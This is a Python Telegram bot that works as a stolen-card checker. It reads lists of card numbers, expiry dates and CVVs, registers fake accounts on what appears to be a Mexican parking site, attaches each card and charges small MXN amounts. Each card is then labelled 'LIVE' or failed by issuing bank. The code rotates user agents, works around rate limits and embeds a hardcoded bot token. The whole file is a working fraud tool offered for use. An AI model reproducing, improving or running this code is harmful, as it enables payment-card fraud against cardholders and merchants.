import json
import logging
import os
import random
import re
import string
import time
import traceback
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
import telebot

BOT_TOKEN = os.getenv(
    "BOT_TOKEN", "8683769348:AAHfqc_ZRJj_tfALTGt3uMBDoiZeuoYK-OY"
).strip()

DOMAIN = "https://park.inde.com.mx"
MAX_WORKERS = 1
MAX_INTENTOS_POR_TARJETA = 1
RATE_LIMIT_EXTRA_SEG = 15
MIN_RATE_LIMIT_WAIT = 68

logging.basicConfig(
    level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s"
)
logger = logging.getLogger(__name__)

BIN_PREFIXES = {
    "557910": "BANCO SANTANDER MEXICO DEBIT 🇲🇽",
    "520416": "BANCO SANTANDER MEXICO 🇲🇽",
    "415231": "BBVA MEXICO DEBIT 🇲🇽",
    "491566": "BBVA MEXICO CREDIT 🇲🇽",
    "526794": "BANORTE MEXICO 🇲🇽",
    "476696": "BANORTE MEXICO 🇲🇽",
    "549113": "CITIBANAMEX MEXICO 🇲🇽",
    "402762": "CITIBANAMEX MEXICO 🇲🇽",
    "518534": "SCOTIABANK MEXICO 🇲🇽",
    "449854": "HSBC MEXICO 🇲🇽",
    "521052": "NU MEXICO CREDIT 🇲🇽",
    "530691": "NU MEXICO CREDIT 🇲🇽",
    "557907": "SPIN BY OXXO DEBIT 🇲🇽",
}

_UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; SM-A536B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
]


def detectar_banco_por_bin(tarjeta_raw):
    digitos = re.sub(r"\D", "", str(tarjeta_raw or ""))
    if len(digitos) < 6:
        return "BANCO NO IDENTIFICADO 🇲🇽"
    for longitud in (8, 6):
        prefijo = digitos[:longitud]
        if prefijo in BIN_PREFIXES:
            return BIN_PREFIXES[prefijo]
    if digitos.startswith("4"):
        return "VISA CARD 🇲🇽"
    if digitos[:2] in ("51", "52", "53", "54", "55") or (
        len(digitos) >= 4 and 2221 <= int(digitos[:4]) <= 2720
    ):
        return "MASTERCARD 🇲🇽"
    if digitos.startswith(("34", "37")):
        return "AMERICAN EXPRESS 🇲🇽"
    return "BANCO NO IDENTIFICADO 🇲🇽"


def calcular_espera_429(texto_respuesta):
    match = re.search(r"(\d+)\s*seg", str(texto_respuesta or ""), flags=re.IGNORECASE)
    base = int(match.group(1)) if match else 0
    return max(MIN_RATE_LIMIT_WAIT, base + RATE_LIMIT_EXTRA_SEG)


def _fresh_xsrf(session):
    raw = session.cookies.get("XSRF-TOKEN", "")
    return urllib.parse.unquote(raw) if raw else ""


def _xhr_headers(session, ua, referer=DOMAIN, extra=None):
    h = {
        "User-Agent": ua,
        "Accept": "application/json",
        "X-Requested-With": "XMLHttpRequest",
        "X-XSRF-TOKEN": _fresh_xsrf(session),
        "Referer": referer,
    }
    if extra:
        h.update(extra)
    return h


class ParkingRunner:
    def __init__(self, domain=DOMAIN, timeout=25):
        self.domain = domain.rstrip("/")
        self.timeout = timeout

    def _gen_usuario(self):
        sufijo = "".join(
            random.choice(string.ascii_lowercase + string.digits)
            for _ in range(9)
        )
        return {
            "name": f"Usuario Test {random.randint(100, 999)}",
            "email": f"user_{sufijo}@gmail.com",
            "password": "TestPass123!",
        }

    def procesar_tarjeta(
        self, carta, mes, ano, cvv, amount=50, modo="charge"
    ):
        banco = detectar_banco_por_bin(carta)
        ini = time.time()
        session = requests.Session()
        ua = random.choice(_UA_POOL)
        intentos = 0

        try:
            try:
                session.get(self.domain, headers={"User-Agent": ua}, timeout=15)
            except Exception:
                pass

            usuario = self._gen_usuario()

            # 1. REGISTER
            reg_payload = {
                "name": usuario["name"],
                "email": usuario["email"],
                "password": usuario["password"],
                "password_confirmation": usuario["password"],
                "terms": "on",
            }
            try:
                r_reg = session.post(
                    f"{self.domain}/register",
                    data=reg_payload,
                    headers=_xhr_headers(session, ua, f"{self.domain}/register"),
                    timeout=30,
                )
                logger.info(
                    "[parking:%s] /register -> status=%s",
                    str(carta)[-4:],
                    r_reg.status_code,
                )
            except Exception as e:
                logger.warning(
                    "[parking:%s] register error: %s\n%s",
                    str(carta)[-4:],
                    e,
                    traceback.format_exc(),
                )

            # 2. LOGIN
            try:
                session.get(
                    f"{self.domain}/login", headers={"User-Agent": ua}, timeout=15
                )
                r_login = session.post(
                    f"{self.domain}/login",
                    data={
                        "email": usuario["email"],
                        "password": usuario["password"],
                        "rememberMe": "on",
                    },
                    headers=_xhr_headers(session, ua, f"{self.domain}/login"),
                    timeout=30,
                )
                logger.info(
                    "[parking:%s] /login -> status=%s",
                    str(carta)[-4:],
                    r_login.status_code,
                )
            except Exception as e:
                logger.warning("[parking:%s] login error: %s", str(carta)[-4:], e)

            # 3. CREATE ACCESS METHOD (type='qr')
            try:
                session.get(
                    f"{self.domain}/access-methods/create",
                    headers={"User-Agent": ua},
                    timeout=15,
                )
            except Exception:
                pass

            num_limpio = re.sub(r"\D", "", str(carta or ""))
            ano_str = re.sub(r"\D", "", str(ano or ""))
            yy = ano_str[-2:].zfill(2) if len(ano_str) >= 2 else "30"

            card_payload = {
                "name": f"MC {num_limpio[-4:]}",
                "type": "qr",
                "number": num_limpio,
                "exp_month": int(str(mes or "1").strip()),
                "exp_year": int(yy),
                "cvc": str(cvv or "").strip(),
            }

            r_am = session.post(
                f"{self.domain}/access-methods",
                json=card_payload,
                allow_redirects=False,
                headers=_xhr_headers(
                    session, ua, f"{self.domain}/access-methods/create"
                ),
                timeout=30,
            )
            logger.info(
                "[parking:%s] /access-methods -> status=%s body=%s",
                num_limpio[-4:],
                r_am.status_code,
                r_am.text[:200],
            )

            pmid = None
            try:
                session.get(
                    f"{self.domain}/balance", headers={"User-Agent": ua}, timeout=15
                )
                r_w_pre = session.get(
                    f"{self.domain}/api/wallet",
                    headers=_xhr_headers(session, ua),
                    timeout=20,
                )
                if r_w_pre.status_code == 200 and r_w_pre.text.startswith("{"):
                    wd = r_w_pre.json().get("data", {})
                    methods = wd.get("access_methods", [])
                    if methods:
                        latest = max(methods, key=lambda x: x.get("id", 0))
                        pmid = str(latest["id"])
            except Exception as ex:
                logger.warning(
                    "[parking:%s] wallet pre error: %s", num_limpio[-4:], ex
                )

            if modo == "auth" or int(amount or 0) == 0:
                status_ok = r_am.status_code in (200, 201, 302) or pmid is not None
                return {
                    "estado_oper": "auth_live" if status_ok else "failed",
                    "mensaje_servicio": (
                        f"TARJETA ASOCIADA (AUTH) id={pmid}"
                        if status_ok
                        else r_am.text[:160]
                    ),
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": 0,
                    "modo": "auth",
                    "banco": banco,
                    "intentos_usados": MAX_INTENTOS_POR_TARJETA,
                }

            # 4. CHARGE via POST /balance
            try:
                session.get(
                    f"{self.domain}/balance", headers={"User-Agent": ua}, timeout=15
                )
            except Exception:
                pass

            charge_payload = {
                "amount": str(amount),
                "payment_method_id": pmid or "",
            }

            while True:
                intentos += 1
                r_charge = session.post(
                    f"{self.domain}/balance",
                    json=charge_payload,
                    allow_redirects=False,
                    headers=_xhr_headers(session, ua, f"{self.domain}/balance"),
                    timeout=60,
                )
                logger.info(
                    "[parking:%s] /balance -> status=%s body=%s",
                    num_limpio[-4:],
                    r_charge.status_code,
                    r_charge.text[:220],
                )

                if r_charge.status_code == 429 and intentos <= 2:
                    espera = calcular_espera_429(r_charge.text)
                    logger.warning(
                        "HTTP 429 en /balance; esperando %ss antes de reintentar...",
                        espera,
                    )
                    time.sleep(espera)
                    continue

                break

            if r_charge.status_code in (200, 201, 302):
                try:
                    cj = r_charge.json()
                    msg = str(cj.get("message", ""))[:150] or json.dumps(cj)[:150]
                except Exception:
                    msg = f"Status {r_charge.status_code}"

                bal = 0.0
                try:
                    session.get(
                        f"{self.domain}/balance",
                        headers={"User-Agent": ua},
                        timeout=15,
                    )
                    r_w2 = session.get(
                        f"{self.domain}/api/wallet",
                        headers=_xhr_headers(session, ua),
                        timeout=20,
                    )
                    if r_w2.status_code == 200 and r_w2.text.startswith("{"):
                        wdata = r_w2.json().get("data", {})
                        bal = float(wdata.get("balance", 0))
                except Exception:
                    pass

                if bal >= float(amount) or "success" in msg.lower() or "exitoso" in msg.lower():
                    estado_final = "charged_live"
                    msg_final = f"Pago confirmado ${amount} MXN (bal={bal})"
                else:
                    estado_final = "failed"
                    msg_final = f"Charge incomplete bal={bal}: {msg[:100]}"

                return {
                    "estado_oper": estado_final,
                    "mensaje_servicio": str(msg_final)[:150],
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": amount,
                    "modo": modo,
                    "banco": banco,
                    "intentos_usados": intentos,
                }

            elif r_charge.status_code == 422:
                try:
                    err = r_charge.json().get("errors", {})
                    detail = "; ".join(
                        [f"{k}:{v[0][:50]}" for k, v in list(err.items())[:3]]
                    )
                except Exception:
                    detail = r_charge.text[:150]
                return {
                    "estado_oper": "failed",
                    "mensaje_servicio": f"Validacion fallida: {detail}"[:150],
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": amount,
                    "modo": modo,
                    "banco": banco,
                    "intentos_usados": intentos,
                }

            else:
                return {
                    "estado_oper": "failed",
                    "mensaje_servicio": f"HTTP {r_charge.status_code} en /balance: {r_charge.text[:120]}"[:150],
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": amount,
                    "modo": modo,
                    "banco": banco,
                    "intentos_usados": intentos,
                }

        except Exception as ex:
            logger.exception("Error en intento HTTP Parking")
            return {
                "estado_oper": "failed",
                "mensaje_servicio": str(ex)[:150],
                "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                "monto": amount,
                "modo": modo,
                "banco": banco,
                "intentos_usados": max(intentos, MAX_INTENTOS_POR_TARJETA),
            }
        finally:
            session.close()

    def proc_arch(self, txt_cuerpo_raw, amount=50, modo="charge"):
        respuestas = []
        lineas = [
            l.strip() for l in (txt_cuerpo_raw or "").splitlines() if l.strip()
        ]
        with ThreadPoolExecutor(max_workers=MAX_WORKERS) as pool:
            futuros = {}
            for linea in lineas:
                partes = linea.split("|") if "|" in linea else linea.split(",")
                if len(partes) < 4:
                    continue
                num, mes, ano, cvc = [p.strip() for p in partes[:4]]
                fut = pool.submit(
                    self.procesar_tarjeta,
                    num,
                    mes,
                    ano,
                    cvc,
                    amount,
                    modo,
                )
                futuros[fut] = linea
            for fut in as_completed(futuros):
                res = fut.result()
                res["origLine"] = futuros[fut]
                respuestas.append(res)
        return respuestas


user_selected_action = {}
runner = ParkingRunner(domain=DOMAIN)
app_telebot = telebot.TeleBot(BOT_TOKEN)


def construir_salida_grafica(detalles, etiqueta_origen):
    modo = detalles.get("modo", "charge")
    estado = detalles.get("estado_oper", "failed")
    emoji = (
        "🟢"
        if estado == "charged_live"
        else ("🟡" if estado == "auth_live" else "🔴")
    )
    status_text = (
        "LIVE CHARGED"
        if estado == "charged_live"
        else (
            "LIVE 3DS / ACTION"
            if estado == "auth_live"
            else ("AUTH FAILED" if modo == "auth" else "CHARGED FAILED")
        )
    )
    importe_txt = f"${detalles.get('monto', 50)} MXN"
    banco = detalles.get("banco") or detectar_banco_por_bin(etiqueta_origen)
    msg = str(detalles.get("mensaje_servicio", "")).replace('"', "")
    tiempo = detalles.get("tiempo_real_duran", "00.00")
    intentos = detalles.get("intentos_usados", MAX_INTENTOS_POR_TARJETA)

    return f"""{emoji} TRANSACCIÓN · {status_text}
━━━━━━━━━━━━━━━━━━━━━━

💳 Tarjeta: {etiqueta_origen}
💰 Importe: {importe_txt}
🏦 Banco: {banco}
🌐 Gateway: PARKING (QR · {intentos} intento{"s" if intentos != 1 else ""})
⏰ Tiempo: {tiempo} s
📡 Estado: {estado.upper()}
📇 Respuesta: {msg}

━━━━━━━━━━━━━━━━━━━━━━
   🗯 G.T.A THE FATHERBOT 🗯"""


@app_telebot.message_handler(commands=["start"])
def saludar_inicio(message):
    markup = telebot.types.ReplyKeyboardMarkup(
        resize_keyboard=True, row_width=2
    )
    markup.add(
        telebot.types.KeyboardButton("🅿️ Parking $50 MXN"),
        telebot.types.KeyboardButton("🅿️ Parking $100 MXN"),
        telebot.types.KeyboardButton("🅿️ Parking $200 MXN"),
        telebot.types.KeyboardButton("🔑 Auth / Asociar ($0)"),
    )
    app_telebot.reply_to(
        message,
        (
            "Parking Runner (1 intento por tarjeta)\n"
            "Comandos: /park [monto] | /auth\n"
            "O selecciona una opción:"
        ),
        reply_markup=markup,
    )


@app_telebot.message_handler(commands=["park"])
def comando_park(message):
    partes = (message.text or "").split()
    monto = 50
    if len(partes) >= 2:
        try:
            val = int(float(partes[1]))
            if val > 0:
                monto = val
        except ValueError:
            pass
    user_selected_action[message.chat.id] = ("charge", monto)
    app_telebot.send_message(
        message.chat.id,
        f"Mándame el archivo .txt o texto con tarjetas para PARKING (modo=charge, monto=${monto} MXN, 1 intento por tarjeta).",
    )


@app_telebot.message_handler(commands=["auth"])
def comando_auth(message):
    user_selected_action[message.chat.id] = ("auth", 0)
    app_telebot.send_message(
        message.chat.id,
        "Mándame el archivo .txt o texto con tarjetas para PARKING (modo=auth, $0 MXN, 1 intento por tarjeta).",
    )


@app_telebot.message_handler(
    func=lambda m: m.text
    in [
        "🅿️ Parking $50 MXN",
        "🅿️ Parking $100 MXN",
        "🅿️ Parking $200 MXN",
        "🔑 Auth / Asociar ($0)",
    ]
)
def manejar_botones(message):
    mapa = {
        "🅿️ Parking $50 MXN": ("charge", 50),
        "🅿️ Parking $100 MXN": ("charge", 100),
        "🅿️ Parking $200 MXN": ("charge", 200),
        "🔑 Auth / Asociar ($0)": ("auth", 0),
    }
    modo, amount = mapa[message.text]
    user_selected_action[message.chat.id] = (modo, amount)
    app_telebot.send_message(
        message.chat.id,
        f"Mándame el archivo .txt o texto con tarjetas para PARKING (modo={modo}, monto=${amount} MXN, 1 intento por tarjeta).",
    )


def ejecutar_lote(message, contenido, modo, amount):
    lineas = [l for l in (contenido or "").splitlines() if l.strip()]
    app_telebot.send_message(
        message.chat.id,
        f"Procesando {len(lineas)} tarjetas en PARKING (${amount} MXN · 1 intento por tarjeta)... ⚡",
    )
    resultados = runner.proc_arch(contenido, amount=amount, modo=modo)
    for res in resultados:
        app_telebot.send_message(
            message.chat.id,
            construir_salida_grafica(res, res.get("origLine", "")),
        )


@app_telebot.message_handler(func=lambda m: m.document is not None)
def manejar_doc(message):
    info = app_telebot.get_file(message.document.file_id)
    data = app_telebot.download_file(info.file_path)
    contenido = data.decode("utf-8", errors="ignore")
    modo, amount = user_selected_action.pop(
        message.chat.id, ("charge", 50)
    )
    ejecutar_lote(message, contenido, modo, amount)


@app_telebot.message_handler(func=lambda m: bool(m.text))
def manejar_texto(message):
    if message.chat.id not in user_selected_action:
        return
    modo, amount = user_selected_action.pop(message.chat.id)
    ejecutar_lote(message, message.text, modo, amount)


if __name__ == "__main__":
    while True:
        try:
            app_telebot.remove_webhook()
        except Exception as exc:
            logger.warning("No se pudo limpiar webhook al iniciar: %s", exc)

        try:
            app_telebot.polling(none_stop=True, interval=0, timeout=20)
        except Exception as exc:
            err_str = str(exc)
            logger.error("Error en polling de Telegram: %s", err_str)
            if "409" in err_str or "Conflict" in err_str:
                time.sleep(15)
            else:
                time.sleep(5)
